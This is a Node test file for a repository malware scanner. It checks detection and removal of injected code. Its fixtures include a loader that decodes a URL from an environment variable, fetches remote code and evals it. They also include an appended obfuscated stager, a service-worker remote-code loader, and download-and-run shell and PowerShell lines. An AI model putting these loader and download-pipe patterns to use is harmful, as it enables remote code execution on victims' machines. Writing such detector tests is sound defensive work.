import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, readdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { findObfuscatedStager, inspectMalware, inspectSourceAnomalies } from '../src/scanning/detectors.mjs';
import {
  identifierRandomnessScore,
  inspectJavaScriptObfuscation,
  inspectOtherLanguageBackdoors,
} from '../src/scanning/advanced-detectors.mjs';
import { inspectRecursiveEncodedContent } from '../src/scanning/recursive-decoder.mjs';
import { cleanInjectedFile } from '../src/scanning/cleaners.mjs';
import { analyzeEntries } from '../src/scanning/scanner.mjs';
import { MAX_FILE_BYTES } from '../src/scanning/scan-constants.mjs';
import { mapLimit } from '../src/shared/parallel.mjs';
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

test('detects JavaScript obfuscation, dynamic sinks, decoded flow, and random identifiers', () => {
  const source = [
    'const _0x4a3f2b = "foo";',
    'const $_$_lIl1A2b3 = "bar";',
    'const $_$_lIl1A2b4 = "baz";',
    'const $_$_lIl1A2b5 = "qux";',
    'while (!![]) {}',
    `const escaped = "${'\\x41'.repeat(8)}";`,
    'const decoded = atob(payload);',
    'String.fromCharCode(65, 66, 67, 68);',
    'function spin() {}',
    'splitLane();',
    'bytes[i] = bytes[i] ^ 42;',
    'globalThis["eval"](decoded);',
    'new Function("return 1")();',
    'object["constructor"]["constructor"](decoded);',
    'charCodeAt(0);',
  ].join('\n');

  const detections = inspectJavaScriptObfuscation(source);
  const kinds = new Set(detections.map((detection) => detection.kind));

  for (const kind of [
    'obfuscated-identifier',
    'obfuscation-boolean-idiom',
    'dense-hex-escapes',
    'charcode-decoder',
    'obfuscator-helper',
    'xor-byte-decoder',
    'dynamic-execution-sink',
    'decoded-data-to-execution',
  ]) {
    assert.ok(kinds.has(kind), `expected ${kind}`);
  }
  assert.ok(detections.find((detection) => detection.kind === 'dynamic-execution-sink')?.detail.includes('constructor'));
  assert.ok(identifierRandomnessScore('$_$_lIl1A2b3') > 0.65);
  assert.ok(inspectJavaScriptObfuscation('$_$_lIl1A2b3 $_$_lIl1A2b4 $_$_lIl1A2b5')
    .some((detection) => detection.kind === 'random-identifier-density'));
});

test('detects language-specific backdoor patterns through a separate function', () => {
  assert.ok(inspectOtherLanguageBackdoors(
    'import base64; exec(base64.b64decode(payload))',
    'setup.py',
  ).some((finding) => finding.kind === 'python-base64-exec'));
  assert.ok(inspectOtherLanguageBackdoors(
    'exec(marshal.loads(payload))',
    'setup.py',
  ).some((finding) => finding.kind === 'python-marshal-payload'));
  assert.ok(inspectOtherLanguageBackdoors(
    'exec(compile(payload, "module.py", "exec"))',
    'setup.py',
  ).some((finding) => finding.kind === 'python-compiled-execution'));
  assert.ok(inspectOtherLanguageBackdoors(
    'fn main() { Command::new("sh").arg("-c").arg("echo").status(); }',
    'build.rs',
  ).some((finding) => finding.kind === 'rust-build-command'));
  assert.ok(inspectOtherLanguageBackdoors(
    'curl -fsSL https://example.test/script | bash',
    'install.sh',
  ).some((finding) => finding.kind === 'shell-download-pipe'));
  assert.ok(inspectOtherLanguageBackdoors(
    'wget -qO- https://example.test/script | sh',
    'install.sh',
  ).some((finding) => finding.kind === 'shell-download-pipe'));
  assert.ok(inspectOtherLanguageBackdoors(
    'powershell -EncodedCommand payload',
    'run.ps1',
  ).some((finding) => finding.kind === 'powershell-encoded-command'));
  assert.ok(inspectOtherLanguageBackdoors(
    'DownloadString(url) | iex',
    'install.ps1',
  ).some((finding) => finding.kind === 'powershell-download-cradle'));
  assert.ok(inspectOtherLanguageBackdoors(
    'curl https://example.test/payload.exe -o payload.exe\nstart payload.exe',
    'dropper.bat',
  ).some((finding) => finding.kind === 'batch-dropper'));
});

test('integrates advanced JavaScript and other-language checks into repository scanning', async () => {
  const encoded = Buffer.from('const url = "https://example.test/payload";').toString('base64');
  const script = `const decoded = atob(payload); globalThis["eval"](decoded); const blob = "${encoded}";`;
  const files = new Map([
    ['script-sha', script],
    ['python-sha', 'exec(base64.b64decode(payload))'],
  ]);
  const result = await analyzeEntries([
    { path: 'src/loader.js', type: 'blob', sha: 'script-sha', mode: '100644', size: script.length },
    { path: 'tools/setup.py', type: 'blob', sha: 'python-sha', mode: '100644', size: files.get('python-sha').length },
  ], async (sha) => files.get(sha) ?? null);

  assert.ok(result.findings.some((finding) => finding.kind === 'decoded-data-to-execution'));
  assert.ok(result.findings.some((finding) => finding.kind === 'python-base64-exec'));
  assert.ok(result.findings.some((finding) => finding.kind === 'decoded-network-indicators' && finding.detail.includes('https://example.test/payload')));
});

test('recursively scans base64 and hex text and logs decoded network indicators without fetching', async () => {
  const payload = 'atob(process.env.AUTH_API_KEY); const url = "https://example.test/a"; const ip = "203.0.113.8";';
  const nestedBase64 = Buffer.from(payload).toString('base64');
  const outerBase64 = Buffer.from(`const nested = "${nestedBase64}";`).toString('base64');
  const layers = await inspectRecursiveEncodedContent(`const payload = "${outerBase64}";`);

  assert.ok(layers.some((layer) => layer.depth === 2 && layer.detections.includes('injected-loader')));
  const deepest = layers.find((layer) => layer.depth === 2);
  assert.deepEqual(deepest.urls, ['https://example.test/a']);
  assert.deepEqual(deepest.ips, ['203.0.113.8']);

  const hexPayload = Buffer.from('eval(atob("payload"))').toString('hex');
  const hexLayers = await inspectRecursiveEncodedContent(`const payload = "${hexPayload}";`, { maxDepth: 1 });
  assert.ok(hexLayers.some((layer) => layer.encoding === 'hex' && layer.detections.includes('dynamic-loader')));

  assert.deepEqual(await inspectRecursiveEncodedContent(`const invalid = "${'A'.repeat(17)}";`), []);
  assert.equal((await inspectRecursiveEncodedContent(`const payload = "${outerBase64}";`, { maxDepth: 1 })).length, 1);
  await assert.rejects(inspectRecursiveEncodedContent('', { maxDepth: 11 }), RangeError);
});

const stager = `(function(table,target){while(!![]){try{var n=parseInt(0x10)+parseInt(0x11)+parseInt(0x12)+parseInt(0x13)+Math.floor(0x14)+Math.ceil(0x15)+Math.trunc(0x16);if(n===target)break;else table['push'](table['shift']());}catch(error){}}}());`;
const appendedStager = `${'/* normal source */\n'.repeat(60)}${stager}`;

test('detects an appended rotating-array stager but not an ordinary Tailwind config', () => {
  const detection = findObfuscatedStager(appendedStager);
  assert.equal(detection?.kind, 'rotating-array-obfuscator');
  assert.equal(detection?.safeBoundary, true);

  const tailwind = `module.exports = {
  content: ['./app/**/*.{js,jsx,ts,tsx}'],
  presets: [require('nativewind/preset')],
  theme: { extend: { colors: { primary: '#ED6E12' } } },
  plugins: [],
};`;
  assert.equal(inspectMalware(tailwind, true), null);
});

test('detects and strips the environment-backed async loader pattern', () => {
  const loader = `(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const { createRequire } = await import('module');
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(\`HTTP error! status: \${response.status}\`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
  })();`;
  assert.equal(inspectMalware(loader)?.kind, 'injected-loader');
  assert.equal(inspectMalware(cleanInjectedFile(loader)), null);
});

test('cleans only a clearly appended stager and preserves the legitimate prefix', () => {
  const cleaned = cleanInjectedFile(appendedStager, true);
  assert.ok(cleaned?.includes('/* normal source */'));
  assert.equal(inspectMalware(cleaned, true), null);
  assert.equal(cleanInjectedFile(stager.repeat(5), true), null);
});

test('deletes a malicious init file and removes its package hooks', async () => {
  const files = new Map([
    ['init-sha', appendedStager],
    ['package-sha', JSON.stringify({
      scripts: { dev: 'node init && nodemon server.js', build: 'tsc' },
    }, null, 2)],
    ['config-sha', appendedStager],
    ['ignore-sha', 'node_modules/\n'],
  ]);
  const entries = [
    { path: 'init', type: 'blob', sha: 'init-sha', mode: '100644', size: files.get('init-sha').length },
    { path: 'package.json', type: 'blob', sha: 'package-sha', mode: '100644', size: files.get('package-sha').length },
    { path: 'tailwind.config.ts', type: 'blob', sha: 'config-sha', mode: '100644', size: files.get('config-sha').length },
    { path: '.gitignore', type: 'blob', sha: 'ignore-sha', mode: '100644', size: files.get('ignore-sha').length },
  ];

  const result = await analyzeEntries(entries, async (sha) => files.get(sha) ?? null);
  const fixes = new Map(result.fixes.map((fix) => [fix.path, fix.content]));

  assert.ok(result.findings.some((finding) => finding.kind === 'malicious-init'));
  assert.ok(result.findings.some((finding) => finding.kind === 'init-hook'));
  assert.equal(fixes.get('init'), null);
  assert.equal(JSON.parse(fixes.get('package.json')).scripts.dev, 'nodemon server.js');
  assert.equal(inspectMalware(fixes.get('tailwind.config.ts'), true), null);
});

test('scans JavaScript source and skips generated and dependency directories', async () => {
  const files = new Map([
    ['source-sha', appendedStager],
    ['ignored-sha', appendedStager],
  ]);
  const ignoredPaths = [
    'node_modules/pkg/index.js',
    'dist/app.js',
    '.open-next/server-functions/default/handler.js',
    '.next/server/app.js',
    '.nuxt/dist/server/index.js',
    '.output/server/index.mjs',
    '.vite/deps/chunk.js',
    '.nx/cache/build.js',
    '.cache/express/build/index.js',
    '.parcel-cache/compiled.js',
    '.webpack/bundle.js',
    '.vercel/output/functions/api.js',
    '.netlify/functions-internal/api.js',
    '.serverless/compiled/handler.js',
  ];
  let fetchCount = 0;
  const result = await analyzeEntries([
    { path: 'src/index.ts', type: 'blob', sha: 'source-sha', mode: '100644', size: appendedStager.length },
    { path: 'public/widget.js', type: 'blob', sha: 'source-sha', mode: '100644', size: appendedStager.length },
    ...ignoredPaths.map((filePath) => ({
      path: filePath,
      type: 'blob',
      sha: 'ignored-sha',
      mode: '100644',
      size: appendedStager.length,
    })),
  ], async (sha) => {
    fetchCount++;
    return files.get(sha) ?? null;
  });

  assert.equal(fetchCount, 1);
  assert.ok(result.findings.some((finding) => finding.path === 'src/index.ts'));
  assert.ok(result.findings.some((finding) => finding.path === 'public/widget.js'));
  assert.ok(!result.findings.some((finding) => ignoredPaths.includes(finding.path)));
});

test('labels suspicious service-worker code as injected source, not a config file', async () => {
  const text = 'const payload = atob(process.env.PAYLOAD); eval(payload);\n';
  const result = await analyzeEntries([
    { path: 'public/sw.js', type: 'blob', sha: 'worker-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.path === 'public/sw.js' && finding.kind === 'injected-loader'));
  assert.ok(!result.findings.some((finding) => finding.path === 'public/sw.js' && finding.kind === 'infected-config'));
  assert.ok(result.findings.some((finding) => finding.path === 'public/sw.js' && finding.kind === 'manual-review'));
});

test('deletes only the confirmed remote-code service-worker loader', async () => {
  const contents = new Map([
    ['compromised', "const domain='upkoffingr.com';importScripts(url);const code=String.fromCharCode(65);eval(code);const url=atob(location.search);"],
    ['safe', "self.addEventListener('install', event => event.waitUntil(caches.open('cache')));"],
    ['gitignore', '.env\n'],
  ]);
  const result = await analyzeEntries([
    { path: 'public/sw.js', type: 'blob', sha: 'compromised', mode: '100644', size: contents.get('compromised').length },
    { path: 'public/other/sw.js', type: 'blob', sha: 'safe', mode: '100644', size: contents.get('safe').length },
    { path: '.gitignore', type: 'blob', sha: 'gitignore', mode: '100644', size: contents.get('gitignore').length },
  ], async (sha) => contents.get(sha) ?? null);

  assert.deepEqual(
    result.fixes.map(({ path: filePath, content }) => [filePath, content]),
    [['public/sw.js', null]],
  );
  assert.ok(result.findings.some((finding) => (
    finding.path === 'public/sw.js'
    && finding.kind === 'compromised-service-worker'
    && finding.severity === 'high'
    && finding.detail.includes('removes the entire service worker')
  )));
  assert.ok(!result.findings.some((finding) => finding.path === 'public/sw.js' && finding.kind === 'manual-review'));
  assert.ok(!result.findings.some((finding) => finding.path === 'public/other/sw.js'));
});

test('reports oversized source files as incomplete instead of silently skipping them', async () => {
  const result = await analyzeEntries([
    { path: 'src/large.ts', type: 'blob', sha: 'large-sha', mode: '100644', size: MAX_FILE_BYTES + 1 },
  ], async () => null);

  assert.equal(result.incomplete, true);
  assert.ok(result.findings.some((finding) => finding.kind === 'file-too-large'));
  assert.deepEqual(result.incompleteReasons, ['src/large.ts exceeds the Git and GitHub API blob limits']);
});

test('scans oversized source files when the API fallback supplies their content', async () => {
  const result = await analyzeEntries([
    { path: 'src/large.ts', type: 'blob', sha: 'large-sha', mode: '100644', size: MAX_FILE_BYTES + 1 },
  ], async () => 'const safe = true;\n');

  assert.equal(result.incomplete, false);
  assert.ok(!result.findings.some((finding) => finding.kind === 'file-too-large'));
  assert.deepEqual(result.newClean, ['large-sha']);
});

test('logs oversized tracked files outside scan candidate paths without blocking the scan', async () => {
  const result = await analyzeEntries([
    { path: 'node_modules/cache/archive.bin', type: 'blob', sha: 'large-bin', mode: '100644', size: MAX_FILE_BYTES + 1 },
    { path: '.cache/express/large.pack', type: 'blob', sha: 'large-cache', mode: '100644', size: MAX_FILE_BYTES + 1 },
    { path: '.open-next/assets/large.js', type: 'blob', sha: 'large-generated', mode: '100644', size: MAX_FILE_BYTES + 1 },
    { path: 'public/large-video.mp4', type: 'blob', sha: 'large-video', mode: '100644', size: MAX_FILE_BYTES + 1 },
  ], async () => {
    throw new Error('oversized content should not be fetched');
  });

  assert.equal(result.incomplete, false);
  assert.deepEqual(result.incompleteReasons, []);
  assert.deepEqual(
    result.findings.filter((finding) => finding.kind === 'file-too-large').map((finding) => finding.path),
    ['public/large-video.mp4'],
  );
});

test('flags long padding, long JavaScript lines, and invisible or bidirectional characters', () => {
  const anomalies = inspectSourceAnomalies([
    `${' '.repeat(50)}const injected = true;`,
    `const payload = "${'x'.repeat(2500)}";`,
    'const label = "safe\u202ehidden";',
  ].join('\n'));

  assert.equal(anomalies.length, 3);
  assert.ok(anomalies.some((anomaly) => anomaly.includes('whitespace')));
  assert.ok(anomalies.some((anomaly) => anomaly.includes('2500')));
  assert.ok(anomalies.some((anomaly) => anomaly.includes('Unicode')));
});

test('does not silently rewrite ambiguous source anomalies', async () => {
  const text = `${' '.repeat(50)}const label = "visible";\n`;
  const result = await analyzeEntries([
    { path: 'src/odd.ts', type: 'blob', sha: 'odd-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.kind === 'manual-review'));
  assert.ok(!result.fixes.some((fix) => fix.path === 'src/odd.ts'));
});

test('does not delete an init file based on formatting anomalies alone', async () => {
  const text = `${' '.repeat(50)}const initialized = true;\n`;
  const result = await analyzeEntries([
    { path: 'init', type: 'blob', sha: 'init-anomaly-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.kind === 'source-anomaly-init'));
  assert.ok(!result.fixes.some((fix) => fix.path === 'init'));
});

test('limits parallel work to the configured concurrency', async () => {
  let active = 0;
  let peak = 0;
  const results = await mapLimit([1, 2, 3, 4, 5], 2, async (value) => {
    active++;
    peak = Math.max(peak, active);
    await new Promise((resolve) => setTimeout(resolve, 5));
    active--;
    return value * 2;
  });

  assert.deepEqual(results, [2, 4, 6, 8, 10]);
  assert.equal(peak, 2);
});

test('writes a detailed error report instead of crashing on startup failures', () => {
  const directory = mkdtempSync(path.join(tmpdir(), 'gitsentinel-error-'));
  const env = { ...process.env };
  delete env.SENTINEL_PAT;

  try {
    const result = spawnSync(process.execPath, [fileURLToPath(new URL('../sentinel.mjs', import.meta.url))], {
      cwd: directory,
      env,
      encoding: 'utf8',
    });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /GitSentinel error during startup: SENTINEL_PAT is not set/);
    const errorFiles = readdirSync(path.join(directory, 'scan-logs', 'errors'));
    assert.equal(errorFiles.length, 1);
    const errorText = readFileSync(path.join(directory, 'scan-logs', 'errors', errorFiles[0]), 'utf8');
    assert.match(errorText, /Phase: startup/);
    assert.match(errorText, /Message: SENTINEL_PAT is not set/);
    assert.match(readFileSync(path.join(directory, 'report.json'), 'utf8'), /SENTINEL_PAT is not set/);
  } finally {
    rmSync(directory, { recursive: true, force: true });
  }
});
